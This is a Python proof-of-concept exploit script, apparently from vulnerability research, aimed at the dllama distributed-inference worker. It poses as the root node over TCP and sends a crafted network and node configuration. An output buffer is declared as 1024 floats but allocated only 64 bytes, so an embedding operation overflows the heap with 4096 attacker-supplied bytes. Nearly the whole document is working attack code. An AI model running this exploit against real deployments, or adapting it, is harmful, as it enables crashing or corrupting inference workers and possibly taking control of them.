#!/usr/bin/env python3
"""Fake-root -> arbitrary-byte heap overflow in dllama worker.

Worker trusts NnBufferConfig.size fields from the root node without checking
that size.nBytes matches the declared dimensions.  A 64-byte output buffer
declared as 1024 F32 elements is overflowed by OP_EMBEDDING, which copies
4096 bytes from the attacker-supplied embedding weight row into it.
"""
import socket, struct, sys, time

ACK = 23571114
host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
port = int(sys.argv[2]) if len(sys.argv) > 2 else 19990
out_nbytes = int(sys.argv[3]) if len(sys.argv) > 3 else 64

def s3d(ft=0, z=0, y=0, x=0, nbytes=0, length=0, nbytesXY=0):
    return struct.pack('<iIIIQQQ', ft, z, y, x, length, nbytes, nbytesXY)

def wstr(s):
    b = s.encode() + b'\0'
    return struct.pack('<I', len(b)) + b

def recv_exact(s, n):
    buf = b''
    while len(buf) < n:
        d = s.recv(n - len(buf))
        if not d: break
        buf += d
    return buf

s = socket.create_connection((host, port), timeout=10)
# serve handshake: nSockets=1, nodeIndex=0
s.sendall(struct.pack('<II', 1, 0)); recv_exact(s, 4)
s.sendall(struct.pack('<I', ACK))
# readNet: nBatches=1, nNodes=1, nPipes=1, pipe0 = 1 float
s.sendall(struct.pack('<I', ACK))
s.sendall(struct.pack('<III', 1, 1, 1))
s.sendall(s3d(0, 1, 1, 1, 4))
s.sendall(wstr('p0'))
s.sendall(struct.pack('<I', 0))
recv_exact(s, 4)
# readNode: 2 buffers, 1 segment, 1 op
s.sendall(struct.pack('<I', ACK))
s.sendall(struct.pack('<III', 0, 2, 1))
# buffer0 (token input): 1 float, 4 bytes
s.sendall(s3d(0, 1, 1, 1, 4)); s.sendall(struct.pack('<B', 1)); s.sendall(wstr('tok'))
# buffer1 (output): declared x=1024 floats (4096 bytes) but only 64 bytes allocated
s.sendall(s3d(0, 1, 1, 1024, out_nbytes)); s.sendall(struct.pack('<B', 1)); s.sendall(wstr('out'))
# segment: nSyncs=0, nOps=1
s.sendall(struct.pack('<II', 0, 1))
# op0: OP_EMBEDDING (=2), index=0, weightSize {F32, z=0, y=1, x=1024, nBytes=4096}
s.sendall(struct.pack('<II', 2, 0))
s.sendall(s3d(0, 0, 1, 1024, 4096, 1024, 4096))
s.sendall(struct.pack('<I', 0))            # configSize
s.sendall(wstr('op0'))
s.sendall(struct.pack('<iIi', 1, 0, 1))    # input: SRC_BUFFER idx0 PNTR_BATCH
s.sendall(struct.pack('<iIi', 1, 1, 1))    # output: SRC_BUFFER idx1 PNTR_BATCH
recv_exact(s, 4)
# weights: nameSize, opName, opIndex, offset, nBytes, payload
payload = (b'A' * 4096)
name = b'op0\0'
s.sendall(struct.pack('<I', len(name)) + name)
s.sendall(struct.pack('<I', 0))                 # opIndex
s.sendall(struct.pack('<Q', 0))                 # offset (NnSize = size_t)
s.sendall(struct.pack('<Q', len(payload)))      # nBytes
s.sendall(payload)
time.sleep(0.2)
# terminate weights
s.sendall(struct.pack('<I', 0))
recv_exact(s, 4)
# control packet -> executor.forward()
s.sendall(struct.pack('<II', 0, 1))
time.sleep(1.2)
s.close()
